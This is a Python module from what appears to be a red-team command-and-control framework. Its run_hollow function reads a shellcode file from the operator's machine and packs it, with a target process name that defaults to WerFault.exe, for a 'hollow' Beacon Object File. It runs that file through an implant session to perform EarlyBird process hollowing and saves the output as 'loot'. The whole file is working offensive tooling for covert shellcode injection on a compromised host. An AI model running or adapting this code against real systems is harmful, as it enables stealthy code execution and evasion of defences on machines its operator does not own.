"""
Execution operations: process hollowing and injection techniques.

Each public function is a standalone entry point callable from action_runner
via python_module command type.
"""

from pathlib import Path

from .base import BaseOperation, save_loot_file


async def run_hollow(op_id: str, session_id: str, params: dict):
    """Execute shellcode via EarlyBird process hollowing (hollow BOF).

    Parameters (from action template):
        process: Target process to hollow (e.g. WerFault.exe)
        shellcode_path: Local path to shellcode binary on operator machine
    """
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    process = params.get("process", "WerFault.exe").strip()
    shellcode_path = params.get("shellcode_path", "").strip()

    if not shellcode_path:
        op.log("No shellcode path provided", level="error")
        return

    sc_path = Path(shellcode_path)
    if not sc_path.exists():
        op.log(f"Shellcode file not found: {sc_path}", level="error")
        return

    shellcode_data = sc_path.read_bytes()
    op.log(f"Loaded shellcode: {sc_path.name} ({len(shellcode_data)} bytes)")

    # Load the hollow BOF
    from .bof import call_bof, get_bof_path, BOFArgsBuffer

    bof_path = get_bof_path("hollow", session.arch)
    if bof_path is None:
        op.log(
            "hollow BOF not found -- install via: armory install hollow",
            level="error",
        )
        return

    bof_data = bof_path.read_bytes()

    # Pack BOF arguments: pe (string) + bin (data)
    args = BOFArgsBuffer()
    args.add_string(process)
    args.add_data(shellcode_data)

    op.log(f"[*] call_extension -- hollow {process} ({sc_path.name})")

    result = await call_bof(session, bof_data, entrypoint="go", bof_args=args.get_buffer())

    if result.Response and result.Response.Err:
        op.log(f"hollow BOF error: {result.Response.Err}", level="error")
        return

    output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
    if output.strip():
        local = save_loot_file(op.op_id, op.session_id, "hollow_output.txt", output.encode())
        op.store_loot(
            "execution",
            "hollow output",
            file_path=local,
            description=f"hollow {process} with {sc_path.name}",
            size_bytes=len(output),
        )
        op.log(f"Output:\n{output.strip()}")
    else:
        op.log("hollow executed (no output)")
